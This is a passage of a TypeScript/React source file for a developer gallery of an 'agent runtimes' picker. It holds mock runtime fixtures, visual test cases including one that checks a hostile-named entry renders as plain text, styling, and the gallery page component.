function Picker({ runtimes, levels, role = '', filter = '' }: { runtimes: RuntimeStatus[]; levels: ChoiceLevels; role?: string; filter?: string }) {
  const log = useLog();
  return (
    <div className="prompt glass rg-prompt">
      <div className="capbar">
        <AgentPicker
          runtimes={runtimes} res={resolveChoice(levels, runtimes)} roleName={role} initialOpen initialFilter={filter}
          onPick={(c) => log(`pick ${c.id} ${c.auth ?? ''}`)} onInstall={(id) => log(`install ${id}`)} onAgents={() => log('agents')}
        />
      </div>
    </div>
  );
}
/** Gemini CLI found, not signed in: a row that needs attention, with its reason. */
const gemini = oc({
  id: 'gemini', name: { key: 'runtime.gemini.name' }, glyph: { text: 'G', hue: 220 }, auth: [{ mode: 'own_login', ready: false, account_label: null, services: [] }],
  candidates: [{ exe: `${HOME}\AppData\Roaming\npm\node_modules\@google\gemini-cli\bundle\gemini.js`, version: '0.31.0', source: 'npm', file_ms: 0, runner: null }],
  checks: [row('found', 'pass'), row('version', 'warn', '0.31.0'), row('sign_in', 'fail', null, { code: 'runtime.not_signed_in', args: { runtime: 'gemini' } })], ready: false,
});
const ALL = [cc(), piPlan, oc(), gemini, missing(oc({ id: 'codex', name: { key: 'runtime.codex.name' }, glyph: { text: 'X', hue: 175 } })), missing(oc({ id: 'goose', name: { key: 'runtime.goose.name' }, glyph: { text: 'g', hue: 95 } }))];

function PickerArea() {
  return (
    <>
      <Spec id="groups" title="Every group: ready (pi in both auth modes; OpenCode untested, deciding some calls itself), one that needs a sign-in, two not installed" note="Picked here: pi. The composer's width in the 1080 and 1440 windows; the popover's room is the frame's." widths={[615, 790]} height={560}>
        {() => <Picker runtimes={ALL} levels={[['task', { id: 'pi' }]]} />}
      </Spec>
      <Spec id="source" title="From the role, which names pi on its own sign-in" widths={[615]} height={560}>
        {() => <Picker runtimes={ALL} levels={[['task', null], ['role', { id: 'pi', auth: 'own_login' }]]} role="文档写手" />}
      </Spec>
      <Spec id="filtered" title="Filtered by typing 'o' (the name shown or the id)" widths={[615]} height={420}>
        {() => <Picker runtimes={ALL} levels={[['app', { id: 'claude-code' }]]} filter="o" />}
      </Spec>
      <Spec id="nomatch" title="A filter nothing matches: only the way to the Agents page" widths={[615]} height={220}>
        {() => <Picker runtimes={ALL} levels={[]} filter="zz" />}
      </Spec>
      <Spec id="notready" title="The project names pi, which is not signed in: the chip's dot is amber (the composer says why under the bar)" widths={[615]} height={420}>
        {() => <Picker runtimes={[cc(), piSignin, missing(oc())]} levels={[['project', { id: 'pi' }]]} />}
      </Spec>
      <Spec id="hostile" title="A user entry with hostile words: shown as text" widths={[615]} height={480}>
        {() => <Picker runtimes={[cc(), hostile, missing(pi())]} levels={[['task', { id: 'acme-agent' }]]} />}
      </Spec>
    </>
  );
}

const AREAS = { page: PageArea, install: InstallArea, onboarding: OnboardingArea, coverage: CoverageArea, picker: PickerArea } as const;
type Area = keyof typeof AREAS;

const CSS = `
.app.rt-gallery { display: flex; flex-direction: column; height: 100%; user-select: text; }
.rg-head { flex: none; display: flex; align-items: center; gap: 14px; height: 44px; padding: 0 20px; background: var(--side); font-size: 12.5px; min-width: 0; }
.rg-head b { white-space: nowrap; }
.rg-head nav { display: flex; gap: 2px; flex: none; }
.rg-head a { display: inline-flex; align-items: center; height: 26px; padding: 0 9px; border-radius: 6px; color: var(--text-3); text-decoration: none; white-space: nowrap; }
.rg-head a:hover { color: var(--text); }
.rg-head a.on { color: var(--text); background: oklch(1 0 0 / 0.08); }
.rg-log { flex: 1; min-width: 0; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; color: var(--text-3); font-size: 12px; text-align: right; }
.rg-scroll { flex: 1; min-height: 0; overflow: auto; padding: 22px 24px 80px; }
.rg-spec { margin-bottom: 34px; }
.rg-spec h3 { margin: 0 0 3px; font-size: 13px; font-weight: 620; }
.rg-note { margin: 0 0 12px; max-width: 900px; font-size: 12px; line-height: 1.55; color: var(--text-3); }
.rg-frames { display: flex; flex-wrap: wrap; align-items: flex-start; gap: 18px 20px; }
.rg-cell { display: grid; gap: 4px; }
.rg-w { font-size: 12px; color: var(--text-4); }
.rg-frame { box-sizing: content-box; display: flex; flex-direction: column; outline: 1px dashed oklch(1 0 0 / 0.09); outline-offset: 6px; border-radius: 4px; }
.rg-frame > * { min-width: 0; }
.rg-main { flex: 1; min-height: 0; display: flex; flex-direction: column; overflow: hidden; border-radius: var(--r-lg); background: var(--bg); box-shadow: 0 0 0 1px var(--line); }
.rg-stack { display: grid; gap: 22px; min-width: 0; }
.rg-prompt { padding: 6px 6px 8px; }
`;

export function RuntimesGallery() {
  const q = new URLSearchParams(window.location.search);
  const area = q.get('area');
  const lang = q.get('lang') === 'en' ? 'en' : null;
  const [last, setLast] = useState('');
  const lines = useRef<string[]>([]);
  const log = (line: string) => {
    lines.current.push(line);
    (window as unknown as { __galLog: string[] }).__galLog = lines.current;
    setLast(line);
  };
  const shown = (Object.keys(AREAS) as Area[]).filter((a) => !area || a === area);
  const href = (a: Area | null, l: string | null) => {
    const p = new URLSearchParams({ gallery: 'runtimes' });
    if (a) p.set('area', a);
    if (l) p.set('lang', l);
    return `?${p}`;
  };
  return (
    <Log.Provider value={log}>
      <Only.Provider value={q.get('only')}>
        <style>{CSS}</style>
        <div className="app rt-gallery">
          <header className="rg-head">
            <b>agent runtimes</b>
            <nav>{(Object.keys(AREAS) as Area[]).map((a) => <a key={a} className={a === area ? 'on' : ''} href={href(a, lang)}>{a}</a>)}</nav>
            <nav><a className={lang ? '' : 'on'} href={href(area as Area | null, null)}>zh-CN</a><a className={lang ? 'on' : ''} href={href(area as Area | null, 'en')}>en</a></nav>
            <span className="rg-log" data-log="">{last}</span>
          </header>
          <main className="rg-scroll">
            {shown.map((a) => { const A = AREAS[a]; return <div key={a} data-area={a}><A /></div>; })}
          </main>
        </div>
      </Only.Provider>
    </Log.Provider>
  );
}
